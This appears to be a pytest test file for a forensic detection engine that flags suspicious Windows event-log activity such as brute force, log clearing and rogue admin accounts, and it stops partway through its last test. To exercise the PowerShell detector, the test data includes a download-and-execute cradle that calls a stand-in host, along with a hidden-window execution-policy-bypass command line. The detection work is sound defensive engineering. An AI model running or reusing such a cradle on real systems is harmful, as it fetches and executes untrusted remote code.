"""Tests for the detection engine and the built-in rules.

Each rule is exercised in isolation with synthetic events, plus a small
integration test through :func:`run_all_detections`.
"""

from __future__ import annotations

from datetime import datetime, timedelta, timezone

import pytest

from dfir_reporter.detections.engine import DetectionConfig, run_all_detections
from dfir_reporter.detections.rules import (
    _EVENT_CHANNELS,
    detect_account_creation_and_group_add,
    detect_brute_force,
    detect_defender,
    detect_log_clearing,
    detect_off_hours_logon,
    detect_rdp_logon,
    detect_scheduled_task,
    detect_service_installation,
    detect_suspicious_powershell,
)
from dfir_reporter.models import Finding, Severity, TimelineEvent

UTC = timezone.utc
BUSINESS = datetime(2026, 1, 10, 10, 0, tzinfo=UTC)  # within 08:00-18:00
OFF_HOURS = datetime(2026, 1, 10, 2, 0, tzinfo=UTC)  # outside working hours


#: Canonical display channel per EventID for test events (real events carry a
#: Channel; the rules now gate on it, so synthetic test events must too).
_CHANNEL_DISPLAY = {
    "security": "Security", "system": "System",
    "microsoft-windows-powershell/operational": "Microsoft-Windows-PowerShell/Operational",
    "microsoft-windows-windows defender/operational":
        "Microsoft-Windows-Windows Defender/Operational",
}


def _channel_for(event_id: int) -> str:
    chans = _EVENT_CHANNELS.get(event_id)
    canon = next(iter(chans)) if chans else "security"
    return _CHANNEL_DISPLAY.get(canon, canon)


def ev(
    event_id: int,
    *,
    minutes: int = 0,
    host: str | None = "WS01",
    user: str | None = "ACME\\jdoe",
    source_host: str | None = None,
    path: str | None = None,
    description: str = "",
    raw: dict | None = None,
    channel: str | None = None,
    base: datetime = BUSINESS,
) -> TimelineEvent:
    raw = dict(raw or {})
    # Provide the correct channel for the EventID unless the caller sets one
    # (negative tests pass a wrong ``channel`` to prove the gate rejects it).
    if channel is not None:
        raw["Channel"] = channel
    elif "Channel" not in raw:
        raw["Channel"] = _channel_for(event_id)
    return TimelineEvent(
        timestamp=base + timedelta(minutes=minutes),
        timestamp_type="generated",
        source_artifact="EventLog",
        host=host,
        event_type="x",
        event_id=event_id,
        user=user,
        source_host=source_host,
        path=path,
        description=description,
        severity=Severity.INFO,
        raw=raw,
    )


# --- brute force ----------------------------------------------------------- #
def test_brute_force_with_success_is_high() -> None:
    # A HIGH candidate compromise requires a genuine REMOTE source shared by the
    # failures and the success (a bare local success is not remote compromise).
    events = [ev(4625, minutes=i, source_host="203.0.113.9") for i in range(5)] + [
        ev(4624, minutes=5, source_host="203.0.113.9")
    ]
    findings = detect_brute_force(events, DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.HIGH
    assert "T1110" in findings[0].mitre_techniques
    assert findings[0].affected_hosts == ["WS01"]
    assert findings[0].recommendation
    assert "203.0.113.9" in findings[0].description  # correlation block shows the source


def test_brute_force_without_success_is_medium() -> None:
    events = [ev(4625, minutes=i) for i in range(6)]
    findings = detect_brute_force(events, DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.MEDIUM


def test_brute_force_below_threshold_no_finding() -> None:
    events = [ev(4625, minutes=i) for i in range(4)]
    assert detect_brute_force(events, DetectionConfig()) == []


def test_brute_force_respects_window() -> None:
    # 5 failures spread over 20 minutes -> never 5 within a 5-minute window.
    events = [ev(4625, minutes=i * 5) for i in range(5)]
    assert detect_brute_force(events, DetectionConfig()) == []


def test_brute_force_few_failures_plus_success_is_high() -> None:
    # 4 failures (below the 5-failure threshold) then a REMOTE success -> HIGH.
    events = [ev(4625, minutes=i, source_host="203.0.113.9") for i in range(4)] + [
        ev(4624, minutes=4, source_host="203.0.113.9")
    ]
    findings = detect_brute_force(events, DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.HIGH


def test_brute_force_too_few_failures_plus_success_no_finding() -> None:
    # 2 failures is below success_threshold (3) -> not flagged.
    events = [ev(4625, minutes=i) for i in range(2)] + [ev(4624, minutes=2)]
    assert detect_brute_force(events, DetectionConfig()) == []


def test_brute_force_ignores_param_noise() -> None:
    # 4625 records with no target user and no source IP are not real logon failures.
    events = [ev(4625, minutes=i, user=None, source_host=None) for i in range(6)]
    assert detect_brute_force(events, DetectionConfig()) == []


def test_brute_force_shows_real_username_in_title() -> None:
    events = [ev(4625, minutes=i, user="administrator", source_host="203.0.113.9")
              for i in range(4)]
    events.append(ev(4624, minutes=4, user="administrator", source_host="203.0.113.9"))
    findings = detect_brute_force(events, DetectionConfig())
    assert len(findings) == 1
    assert "administrator" in findings[0].title
    assert "bilinmeyen hesap" not in findings[0].title  # real name, not the unknown fallback


# --- brute force: correlation correctness (P0 hardening) ------------------- #
def _fail(minutes, **kw):
    return ev(4625, minutes=minutes, **kw)


def test_brute_force_loopback_uac_is_not_compromise() -> None:
    """::1 (loopback) failures + a local success (e.g. a consent.exe UAC prompt)
    must NOT be reported as a successful/ remote account compromise."""
    events = [_fail(i, source_host="::1", user="Administrator") for i in range(6)]
    events.append(ev(4624, minutes=6, source_host="::1", user="Administrator"))
    findings = detect_brute_force(events, DetectionConfig())
    assert len(findings) == 1
    f = findings[0]
    assert f.severity is Severity.LOW               # local-auth, downgraded
    assert "203" not in f.title and "başarılı brute" not in f.title.lower()


def test_brute_force_unrelated_success_not_merged() -> None:
    """Failures from a remote attacker must not be fused with an unrelated
    successful logon that came from a different source."""
    events = [_fail(i, source_host="203.0.113.9") for i in range(5)]
    events.append(ev(4624, minutes=5, source_host="10.0.0.5"))  # different source
    findings = detect_brute_force(events, DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.MEDIUM  # attempt, no correlated success


def test_brute_force_different_source_ips_not_one_cluster() -> None:
    """Three failures from each of two different source IPs are two separate
    contexts, neither reaching the 5-failure threshold on its own."""
    events = [_fail(i, source_host="203.0.113.9") for i in range(3)]
    events += [_fail(i, source_host="203.0.113.10") for i in range(3)]
    assert detect_brute_force(events, DetectionConfig()) == []


def test_brute_force_different_logon_types_not_one_attack() -> None:
    """Failures of different logon types are different contexts (3 network + 3
    RDP), so neither reaches the threshold."""
    net = {"Payload": '{"EventData":{"Data":[{"@Name":"LogonType","#text":"3"}]}}'}
    rdp = {"Payload": '{"EventData":{"Data":[{"@Name":"LogonType","#text":"10"}]}}'}
    events = [_fail(i, source_host="203.0.113.9", raw=net) for i in range(3)]
    events += [_fail(i, source_host="203.0.113.9", raw=rdp) for i in range(3)]
    assert detect_brute_force(events, DetectionConfig()) == []


def test_brute_force_no_success_remote_is_attempt() -> None:
    events = [_fail(i, source_host="203.0.113.9") for i in range(6)]
    findings = detect_brute_force(events, DetectionConfig())
    assert len(findings) == 1 and findings[0].severity is Severity.MEDIUM


def test_brute_force_username_case_normalized() -> None:
    """`administrator` and `Administrator` failures are one account (Windows
    accounts are case-insensitive)."""
    events = [_fail(i, user="administrator", source_host="203.0.113.9") for i in range(3)]
    events += [_fail(i + 3, user="Administrator", source_host="203.0.113.9") for i in range(3)]
    findings = detect_brute_force(events, DetectionConfig())
    assert len(findings) == 1  # 6 failures in one cluster
    assert findings[0].severity is Severity.MEDIUM


def test_brute_force_name_only_remote_source_not_downgraded() -> None:
    """A source computer NAME (no IP field) that is NOT this host must be treated
    as a remote origin — a real remote compromise from a name-identified source
    must NOT be silently downgraded to LOW local-authentication. Regression P1."""
    events = [_fail(i, user="administrator", source_host="ATTACKER-PC") for i in range(5)]
    events.append(ev(4624, minutes=5, user="administrator", source_host="ATTACKER-PC"))
    findings = detect_brute_force(events, DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.HIGH               # candidate compromise, not LOW
    assert "yerel kimlik doğrulama" not in findings[0].title.lower()


def test_brute_force_genuine_local_sources_still_low() -> None:
    """Genuine local origins must KEEP the local-auth (LOW, not compromise)
    behavior: a loopback success, and a success whose source name IS this host."""
    loop = [_fail(i, user="administrator", source_host="::1") for i in range(5)]
    loop.append(ev(4624, minutes=5, user="administrator", source_host="::1"))
    f_loop = detect_brute_force(loop, DetectionConfig())
    assert len(f_loop) == 1 and f_loop[0].severity is Severity.LOW

    # source name == the host itself (a local console/UAC sequence) -> still local,
    # including the host's own FQDN (short-form comparison).
    for self_name in ("WS01", "WS01.corp.local"):
        same = [_fail(i, user="administrator", source_host=self_name) for i in range(5)]
        same.append(ev(4624, minutes=5, user="administrator", source_host=self_name))
        f_same = detect_brute_force(same, DetectionConfig())
        assert len(f_same) == 1 and f_same[0].severity is Severity.LOW, self_name


def test_brute_force_missing_fields_do_not_crash() -> None:
    """Events missing user / source / payload must be handled without error."""
    events = [ev(4625, minutes=i, user=None, source_host="203.0.113.9") for i in range(6)]
    findings = detect_brute_force(events, DetectionConfig())
    assert len(findings) == 1  # keyed by source even with no user
    # And a completely empty 4625 (no user, no source) is ignored as param-noise.
    assert detect_brute_force(
        [ev(4625, minutes=i, user=None, source_host=None) for i in range(6)], DetectionConfig()
    ) == []


# --- rdp ------------------------------------------------------------------- #
def test_rdp_from_public_source_is_medium() -> None:
    e = ev(4624, source_host="203.0.113.7", description="Logon [Logon type 10: RDP]")
    findings = detect_rdp_logon([e], DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.MEDIUM
    assert "T1021.001" in findings[0].mitre_techniques


def test_rdp_from_internal_source_no_finding() -> None:
    e = ev(4624, source_host="10.0.0.5", description="[Logon type 10: RDP]")
    assert detect_rdp_logon([e], DetectionConfig()) == []


def test_rdp_trusted_source_allowlist() -> None:
    config = DetectionConfig(trusted_rdp_sources=["203.0.113.7"])
    e = ev(4624, source_host="203.0.113.7", description="[Logon type 10: RDP]")
    assert detect_rdp_logon([e], config) == []


def test_rdp_baseline_takes_cidr_ranges_and_names_in_any_case() -> None:
    config = DetectionConfig(trusted_rdp_sources=["10.10.0.0/16", "Jump01", ""])
    rdp = "[Logon type 10: RDP]"
    assert detect_rdp_logon([ev(4624, source_host="10.10.4.7", description=rdp)], config) == []
    assert detect_rdp_logon(
        [ev(4624, source_host="JUMP01.acme.local", description=rdp)], config) == []
    # With a baseline, an internal address outside it is reported.
    found = detect_rdp_logon([ev(4624, source_host="10.20.4.7", description=rdp)], config)
    assert len(found) == 1 and "10.20.4.7" in found[0].description


def test_rdp_placeholder_source_is_never_unusual() -> None:
    config = DetectionConfig(trusted_rdp_sources=["203.0.113.7"])
    for source in ("-", "0.0.0.0", "::", "127.0.0.1", "::1", "169.254.3.4"):
        e = ev(4624, source_host=source, description="[Logon type 10: RDP]")
        assert detect_rdp_logon([e], config) == [], source
        assert detect_rdp_logon([e], DetectionConfig()) == [], source


# --- off-hours ------------------------------------------------------------- #
def test_off_hours_interactive_logon_is_medium() -> None:
    e = ev(4624, base=OFF_HOURS, description="[Logon type 2: interactive]")
    findings = detect_off_hours_logon([e], DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.MEDIUM


def test_business_hours_logon_no_finding() -> None:
    e = ev(4624, base=BUSINESS, description="[Logon type 2: interactive]")
    assert detect_off_hours_logon([e], DetectionConfig()) == []


def test_off_hours_excludes_system_and_machine_accounts() -> None:
    """System/service/session/machine accounts are normal around-the-clock OS
    behavior, not human off-hours logons. A REAL machine account is recognized only
    by its ``$`` suffix (case-insensitively)."""
    for account in ("SYSTEM", "DWM-1", "UMFD-0", "WS01$", "ws01$", "Ws01$"):
        e = ev(4624, base=OFF_HOURS, user=account, description="[Logon type 2: interactive]")
        assert detect_off_hours_logon([e], DetectionConfig()) == [], account


def test_off_hours_does_not_exclude_a_user_merely_named_after_a_host() -> None:
    """A username that only MATCHES a host in the case is NOT a machine account.

    An attacker can name an account after any host; treating a name match alone as
    proof of a machine identity let a masquerading account (e.g. the pilot's local
    user "WORKSTATION-01") be auto-excluded from off-hours review. The `ev()`
    default host is "WS01", so `user="WS01"` is exactly this shape — it must still
    produce a finding, matching the ``$``-suffix rule already applied in
    :mod:`dfir_reporter.detections.benign`."""
    for user in ("WS01", "ws01", "Ws01"):  # host-name match, no "$" -> still human
        e = ev(4624, base=OFF_HOURS, user=user, host="WS01",
               description="[Logon type 2: interactive]")
        findings = detect_off_hours_logon([e], DetectionConfig())
        assert len(findings) == 1, user
        assert findings[0].severity is Severity.MEDIUM


def test_off_hours_and_benign_agree_on_the_same_account_shape() -> None:
    """rules.py and benign.py must not contradict each other on the same account:
    both now recognize a machine account ONLY via the shared ``$``-suffix rule
    (:func:`dfir_reporter.detections.accounts.is_machine_account`)."""
    from dfir_reporter.detections.accounts import is_machine_account
    from dfir_reporter.detections.benign import _benign_account
    from dfir_reporter.models import Finding

    host_named_user = "WORKSTATION-01"  # matches a host, no "$" -> a real human user
    real_machine = "WORKSTATION-01$"    # a genuine Windows machine account

    # rules.py: off-hours must fire for the host-named user, not for the machine account.
    human_evt = ev(4624, base=OFF_HOURS, user=host_named_user, host="WORKSTATION-01",
                   description="[Logon type 2: interactive]")
    machine_evt = ev(4624, base=OFF_HOURS, user=real_machine, host="WORKSTATION-01",
                      description="[Logon type 2: interactive]")
    assert len(detect_off_hours_logon([human_evt], DetectionConfig())) == 1
    assert detect_off_hours_logon([machine_evt], DetectionConfig()) == []

    # benign.py: an account-creation finding for the host-named user must NOT be
    # auto-cleared; for the real machine account it remains benign-eligible.
    def acct_finding(user: str) -> Finding:
        created = TimelineEvent(
            timestamp=OFF_HOURS, timestamp_type="generated", source_artifact="EventLog",
            host="WORKSTATION-01", event_type="Account Created", event_id=4720,
            user=user, source_host=None, path=None, description="",
            severity=Severity.MEDIUM, raw={},
        )
        return Finding(
            title="acct", severity=Severity.HIGH, description="d",
            mitre_techniques=["T1136"], affected_hosts=["WORKSTATION-01"],
            supporting_events=[created], recommendation="r",
        )

    assert _benign_account(acct_finding(host_named_user), DetectionConfig()) is None
    assert _benign_account(acct_finding(real_machine), DetectionConfig()) is not None
    assert is_machine_account(host_named_user) is False
    assert is_machine_account(real_machine) is True


def test_off_hours_uses_structured_logon_type_language_independent() -> None:
    """Logon type must come from the structured payload, not the (localized)
    description text — so the rule fires regardless of report language."""
    raw = {"Payload": '{"EventData":{"Data":[{"@Name":"LogonType","#text":"2"}]}}'}
    e = ev(4624, base=OFF_HOURS, user="ACME\\jdoe", description="Oturum türü: 2 (interaktif)",
           raw=raw)
    findings = detect_off_hours_logon([e], DetectionConfig())
    assert len(findings) == 1  # structured LogonType=2 read despite Turkish description


def test_off_hours_dropped_without_corroboration() -> None:
    """A standalone off-hours logon is suppressed by the engine post-pass."""
    raw = {"Payload": '{"EventData":{"Data":[{"@Name":"LogonType","#text":"2"}]}}'}
    e = ev(4624, base=OFF_HOURS, user="ACME\\jdoe", host="WS01", raw=raw)
    findings = run_all_detections([e], DetectionConfig())
    assert not any("T1078" in f.mitre_techniques for f in findings)


def test_off_hours_kept_with_corroboration() -> None:
    """An off-hours logon is kept when the same host has another genuine finding."""
    raw = {"Payload": '{"EventData":{"Data":[{"@Name":"LogonType","#text":"2"}]}}'}
    off = ev(4624, base=OFF_HOURS, user="ACME\\jdoe", host="WS01", raw=raw)
    logclear = ev(1102, base=OFF_HOURS, host="WS01")  # corroborating genuine finding
    findings = run_all_detections([off, logclear], DetectionConfig())
    assert any("T1078" in f.mitre_techniques for f in findings)


# --- service / task / log clearing ---------------------------------------- #
def test_service_install_is_medium() -> None:
    findings = detect_service_installation([ev(7045, path=r"C:\evil.exe")], DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.MEDIUM
    assert "T1543.003" in findings[0].mitre_techniques
    assert "evil.exe" in findings[0].description


def test_scheduled_task_is_medium() -> None:
    findings = detect_scheduled_task([ev(4698)], DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.MEDIUM
    assert "T1053.005" in findings[0].mitre_techniques


def test_log_clearing_is_high() -> None:
    findings = detect_log_clearing([ev(1102)], DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.HIGH
    assert "T1070.001" in findings[0].mitre_techniques


# --- account creation + group add ----------------------------------------- #
def _pl(**fields) -> dict:
    """A raw event dict carrying a structured EvtxECmd Payload with these fields."""
    import json

    data = [{"@Name": k, "#text": v} for k, v in fields.items()]
    return {"Payload": json.dumps({"EventData": {"Data": data}})}


_ADMINS_SID = "S-1-5-32-544"     # Administrators (privileged)
_USERS_SID = "S-1-5-32-545"      # Users (NOT privileged)


def _created(minutes, sid, name):
    return ev(4720, minutes=minutes, user=name, raw=_pl(TargetUserName=name, TargetSid=sid))


def _added(minutes, member_sid, member_name, group_name, group_sid):
    return ev(4732, minutes=minutes, raw=_pl(
        MemberSid=member_sid, MemberName=member_name,
        TargetUserName=group_name, TargetSid=group_sid))


def test_account_creation_then_admin_group_add_is_high() -> None:
    created = _created(0, "S-1-5-21-1-2-3-1105", "eviluser")
    added = _added(2, "S-1-5-21-1-2-3-1105", "-", "Administrators", _ADMINS_SID)
    findings = detect_account_creation_and_group_add([created, added], DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.HIGH
    assert {"T1136", "T1098"}.issubset(set(findings[0].mitre_techniques))
    assert "ayrıcalıklı" in findings[0].title
    assert "SID eşleşmesi" in findings[0].description  # correlation method shown


def test_account_added_to_users_group_is_not_privileged() -> None:
    """Adding a new account only to the Users group is NOT a privileged change."""
    created = _created(0, "S-1-5-21-1-2-3-1200", "svc_app")
    added = _added(1, "S-1-5-21-1-2-3-1200", "-", "Users", _USERS_SID)
    findings = detect_account_creation_and_group_add([created, added], DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.LOW
    assert "ayrıcalıklı" not in findings[0].title


def test_account_different_member_not_correlated() -> None:
    """A creation and a group-add of DIFFERENT accounts must not be fused."""
    created = _created(0, "S-1-5-21-1-2-3-1300", "alice")
    added = _added(1, "S-1-5-21-1-2-3-9999", "-", "Administrators", _ADMINS_SID)  # bob's SID
    assert detect_account_creation_and_group_add([created, added], DetectionConfig()) == []


def test_account_name_differs_same_sid_correlates() -> None:
    """Same SID, different displayed name (e.g. domain-qualified) still matches."""
    created = _created(0, "S-1-5-21-1-2-3-1400", "newadmin")
    added = _added(1, "S-1-5-21-1-2-3-1400", "CORP\\newadmin", "Administrators", _ADMINS_SID)
    findings = detect_account_creation_and_group_add([created, added], DetectionConfig())
    assert len(findings) == 1 and findings[0].severity is Severity.HIGH


def test_account_same_name_different_sid_not_correlated() -> None:
    """Different SIDs must NOT be fused even when the usernames look identical."""
    created = _created(0, "S-1-5-21-1-2-3-1500", "admin")
    added = _added(1, "S-1-5-21-9-9-9-1500", "admin", "Administrators", _ADMINS_SID)
    assert detect_account_creation_and_group_add([created, added], DetectionConfig()) == []


def test_account_localized_group_name_privileged_via_sid() -> None:
    """A localized group name (Turkish 'Yöneticiler') is still recognized as
    privileged because the SID (S-1-5-32-544) is authoritative."""
    created = _created(0, "S-1-5-21-1-2-3-1600", "kotu")
    added = _added(1, "S-1-5-21-1-2-3-1600", "-", "Yöneticiler", _ADMINS_SID)
    findings = detect_account_creation_and_group_add([created, added], DetectionConfig())
    assert len(findings) == 1 and findings[0].severity is Severity.HIGH


def test_account_missing_sids_fall_back_to_name() -> None:
    """With no SIDs on either side, correlation falls back to the username."""
    created = ev(4720, minutes=0, user="jdoe2", raw=_pl(TargetUserName="jdoe2"))
    added = ev(4732, minutes=1, raw=_pl(MemberName="jdoe2", TargetUserName="Administrators"))
    findings = detect_account_creation_and_group_add([created, added], DetectionConfig())
    assert len(findings) == 1
    assert "kullanıcı adı eşleşmesi" in findings[0].description


def test_account_creation_without_group_add_no_finding() -> None:
    created = _created(0, "S-1-5-21-1-2-3-1700", "x")
    assert detect_account_creation_and_group_add([created], DetectionConfig()) == []


def test_account_group_add_outside_window_no_finding() -> None:
    """Same account, but the add is outside the window -> not correlated."""
    created = _created(0, "S-1-5-21-1-2-3-1800", "y")
    added = _added(30, "S-1-5-21-1-2-3-1800", "-", "Administrators", _ADMINS_SID)
    assert detect_account_creation_and_group_add([created, added], DetectionConfig()) == []


# --- powershell ------------------------------------------------------------ #
def test_suspicious_powershell_is_high() -> None:
    e = ev(4104, raw={"PayloadData1": "IEX (New-Object Net.WebClient).DownloadString('http://x')"})
    findings = detect_suspicious_powershell([e], DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.HIGH
    assert "T1059.001" in findings[0].mitre_techniques
    assert "downloadstring" in findings[0].description.lower()


def test_benign_powershell_no_finding() -> None:
    e = ev(4104, raw={"PayloadData1": "Get-ChildItem C:\\Users"})
    assert detect_suspicious_powershell([e], DetectionConfig()) == []


# --- defender -------------------------------------------------------------- #
def test_defender_detection_is_high_with_threat_name() -> None:
    e = ev(1116, raw={"PayloadData1": "Threat Name: Trojan:Win32/Test"})
    findings = detect_defender([e], DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.HIGH
    assert "Trojan:Win32/Test" in findings[0].description


# --- engine ---------------------------------------------------------------- #
def test_run_all_detections_sorted_by_severity() -> None:
    events = [ev(1102, minutes=0), ev(7045, minutes=1, path=r"C:\x.exe")]
    findings = run_all_detections(events, DetectionConfig())
    assert len(findings) >= 2
    severities = [f.severity for f in findings]
    assert severities == sorted(severities, reverse=True)


def test_run_all_detections_empty_timeline() -> None:
    assert run_all_detections([], DetectionConfig()) == []


# --- config ---------------------------------------------------------------- #
def test_config_defaults_when_file_missing(tmp_path) -> None:
    config = DetectionConfig.from_yaml(tmp_path / "nope.yaml")
    assert config.brute_force_threshold == 5
    assert config.working_hours_start == 8


def test_config_from_yaml_overrides(tmp_path) -> None:
    path = tmp_path / "d.yaml"
    path.write_text(
        "brute_force:\n  threshold: 3\n  window_minutes: 2\nworking_hours:\n  start: 9\n",
        encoding="utf-8",
    )
    config = DetectionConfig.from_yaml(path)
    assert config.brute_force_threshold == 3
    assert config.brute_force_window_minutes == 2
    assert config.working_hours_start == 9
    assert config.working_hours_end == 18  # untouched default


def test_config_invalid_values_fall_back_to_defaults() -> None:
    config = DetectionConfig.from_mapping(
        {"brute_force": {"threshold": "high"}, "working_hours": {"start": 25, "end": 30}}
    )
    assert config.brute_force_threshold == 5  # bad int -> default
    assert config.working_hours_start == 8  # out-of-range -> default
    assert config.working_hours_end == 18


def test_config_non_dict_section_does_not_crash() -> None:
    config = DetectionConfig.from_mapping({"brute_force": [1, 2, 3]})
    assert config.brute_force_threshold == 5


# --- regression tests for review fixes ------------------------------------- #
def test_brute_force_reports_each_distinct_burst() -> None:
    burst1 = [ev(4625, minutes=i) for i in range(6)]
    burst2 = [ev(4625, minutes=16 * 60 + i) for i in range(6)]  # ~16h later
    findings = detect_brute_force(burst1 + burst2, DetectionConfig())
    assert len(findings) == 2


def test_brute_force_sustained_keeps_all_events() -> None:
    sustained = [ev(4625, minutes=i) for i in range(30)]  # 1/min for 30 min
    findings = detect_brute_force(sustained, DetectionConfig())
    assert len(findings) == 1
    assert len(findings[0].supporting_events) == 30


def test_defender_prefers_malware_name_over_username() -> None:
    e = ev(1116, raw={"PayloadData1": "User Name: ACME\\jdoe", "PayloadData2": "Threat Name: Trojan:Win32/EICAR"})
    findings = detect_defender([e], DetectionConfig())
    assert len(findings) == 1
    assert "Trojan:Win32/EICAR" in findings[0].description
    assert "jdoe" not in findings[0].description
    # A Defender detection is deliberately NOT auto-mapped to a MITRE technique
    # (a detection alone is not evidence of a specific ATT&CK technique).
    assert findings[0].mitre_techniques == []


def test_powershell_benign_flags_not_triggered() -> None:
    benign = [
        ev(4104, raw={"PayloadData1": "Get-ChildItem -Hidden C:\\hidden_folder"}),
        ev(4104, raw={"PayloadData1": "$bypass = 1"}),
    ]
    assert detect_suspicious_powershell(benign, DetectionConfig()) == []


def test_powershell_anchored_flags_are_high() -> None:
    e = ev(4104, raw={"PayloadData1": "powershell -WindowStyle Hidden -ExecutionPolicy Bypass"})
    findings = detect_suspicious_powershell([e], DetectionConfig())
    assert len(findings) == 1
    assert findings[0].severity is Severity.HIGH


def test_off_hours_supports_overnight_window() -> None:
    config = DetectionConfig(working_hours_start=22, working_hours_end=6)
    on_shift = ev(4624, base=datetime(2026, 1, 10, 23, 0, tzinfo=UTC), description="[Logon type 2: interactive]")
    off_shift = ev(4624, base=datetime(2026, 1, 10, 10, 0, tzinfo=UTC), description="[Logon type 2: interactive]")
    assert detect_off_hours_logon([on_shift], config) == []
    assert len(detect_off_hours_logon([off_shift], config)) == 1


def test_account_custom_privileged_group_via_config_name_fallback() -> None:
    """A custom group whose SID has an unrecognized RID must fall back to the
    configured privileged_groups NAME list (not be force-classified as
    non-privileged by the SID short-circuit). Regression P1."""
    from dfir_reporter.detections.accounts import is_privileged_group, is_privileged_group_sid

    # Unknown RID -> None (unknown), so the name fallback applies.
    assert is_privileged_group_sid("S-1-5-21-1-2-3-3105") is None
    assert is_privileged_group("ServerAdmins", "S-1-5-21-1-2-3-3105", ["ServerAdmins"]) is True
    assert is_privileged_group("ServerAdmins", "S-1-5-21-1-2-3-3105", []) is False  # not configured

    # End to end through the rule with config.privileged_groups set.
    config = DetectionConfig(privileged_groups=["ServerAdmins"])
    created = _created(0, "S-1-5-21-1-2-3-3200", "svc")
    added = _added(1, "S-1-5-21-1-2-3-3200", "-", "ServerAdmins", "S-1-5-21-1-2-3-3105")
    findings = detect_account_creation_and_group_add([created, added], config)
    assert len(findings) == 1 and findings[0].severity is Severity.HIGH
    assert "ayrıcalıklı" in findings[0].title


def test_account_users_group_never_privileged_even_if_misconfigured() -> None:
    """Well-known non-privileged groups (Users/Guests) must never be treated as
    privileged — not even if their name is (mistakenly) in the config list, since
    their SID is authoritative. Regression P1."""
    from dfir_reporter.detections.accounts import is_privileged_group

    assert is_privileged_group("Users", _USERS_SID, []) is False
    assert is_privileged_group("Users", _USERS_SID, ["Users"]) is False  # config typo ignored
    assert is_privileged_group("Guests", "S-1-5-32-546", ["Guests"]) is False
    # And through the rule: a create + add to Users stays LOW / not privileged.
    created = _created(0, "S-1-5-21-1-2-3-3300", "u")
    added = _added(1, "S-1-5-21-1-2-3-3300", "-", "Users", _USERS_SID)
    findings = detect_account_creation_and_group_add(
        [created, added], DetectionConfig(privileged_groups=["Users"]))
    assert len(findings) == 1 and findings[0].severity is Severity.LOW
    assert "ayrıcalıklı" not in findings[0].title


def test_account_creation_two_creations_one_add_single_finding() -> None:
    # Two creations, but only bob is added to a group -> one finding, correlated
    # to bob (alice's unrelated creation is not fused in).
    events = [
        _created(0, "S-1-5-21-1-2-3-2001", "alice"),
        _created(1, "S-1-5-21-1-2-3-2002", "bob"),
        _added(2, "S-1-5-21-1-2-3-2002", "-", "Administrators", _ADMINS_SID),
    ]
    findings = detect_account_creation_and_group_add(events, DetectionConfig())
    assert len(findings) == 1  # one per host, group-add attributed once
    assert "bob" in findings[0].description and "alice" not in findings[0].description


def assert_valid_finding(finding) -> None:
    assert finding.title
    assert finding.description
    assert finding.recommendation
    assert finding.supporting_events
    # mitre_techniques MAY be empty for detections that must not be force-mapped
    # to an ATT&CK technique (e.g. a Defender detection); everything else carries
    # at least one technique.
    assert finding.mitre_techniques or _finding_kind_is_defender(finding)
    assert finding.affected_hosts


def _finding_kind_is_defender(finding) -> bool:
    return bool({e.event_id for e in finding.supporting_events} & {1116, 1117})


def test_all_findings_are_well_formed() -> None:
    events = [
        ev(1102, minutes=0),
        ev(7045, minutes=1, path=r"C:\x.exe"),
        ev(4624, minutes=2, source_host="203.0.113.7", description="[Logon type 10: RDP]"),
        ev(1116, minutes=3, raw={"PayloadData1": "Threat Name: Trojan:Win32/Test"}),
    ]
    findings = run_all_detections(events, DetectionConfig())
    assert findings
    for finding in findings:
        assert_valid_finding(finding)


# --- channel/provider gate: EventID alone must never match (P0-1 regression) --
_WRONG_CHANNEL = "Microsoft-Windows-ShellCommon-StartLayoutPopulation/Operational"


def _b_logclear(ch):
    return [ev(1102, channel=ch)]


def _b_defender(ch):
    return [ev(1116, channel=ch, raw=_pl(**{"Threat Name": "Trojan:Win32/EICAR"}))]


def _b_powershell(ch):
    return [ev(4104, channel=ch,
               raw=_pl(ScriptBlockText="IEX (New-Object Net.WebClient).downloadstring('http://x')"))]


def _b_service(ch):
    return [ev(7045, channel=ch, path=r"C:\evil.exe")]


def _b_schtask(ch):
    return [ev(4698, channel=ch)]


def _b_brute(ch):
    return [ev(4625, minutes=i, channel=ch, user="administrator",
               source_host="203.0.113.9") for i in range(6)]


def _b_rdp(ch):
    return [ev(4624, channel=ch, source_host="203.0.113.7", raw=_pl(LogonType="10"))]


def _b_offhours(ch):
    return [ev(4624, channel=ch, base=OFF_HOURS, user="ACME\\jdoe", raw=_pl(LogonType="2"))]


def _b_account(ch):
    return [
        ev(4720, channel=ch, raw=_pl(TargetUserName="eviluser", TargetSid="S-1-5-21-1-2-3-1")),
        ev(4732, minutes=1, channel=ch, raw=_pl(
            MemberSid="S-1-5-21-1-2-3-1", MemberName="-",
            TargetUserName="Administrators", TargetSid=_ADMINS_SID)),
    ]


_GATED_RULES = [
    ("log_clearing", detect_log_clearing, _b_logclear, "Security"),
    ("log_clearing_104", detect_log_clearing, (lambda ch: [ev(104, channel=ch)]), "System"),
    ("defender", detect_defender, _b_defender, "Microsoft-Windows-Windows Defender/Operational"),
    ("powershell", detect_suspicious_powershell, _b_powershell,
     "Microsoft-Windows-PowerShell/Operational"),
    ("service", detect_service_installation, _b_service, "System"),
    ("scheduled_task", detect_scheduled_task, _b_schtask, "Security"),
    ("brute_force", detect_brute_force, _b_brute, "Security"),
    ("rdp", detect_rdp_logon, _b_rdp, "Security"),
    ("off_hours", detect_off_hours_logon, _b_offhours, "Security"),
    ("account", detect_account_creation_and_group_add, _b_account, "Security"),
]


@pytest.mark.parametrize("name,rule,build,channel", _GATED_RULES, ids=[r[0] for r in _GATED_RULES])
def test_channel_gate_positive_and_negative(name, rule, build, channel) -> None:
    """Each EVTX rule matches ONLY in the correct channel: the same EventID in a
    wrong channel, or with no channel at all, must produce no finding
    (EventID alone never matches). Regression for P0-1."""
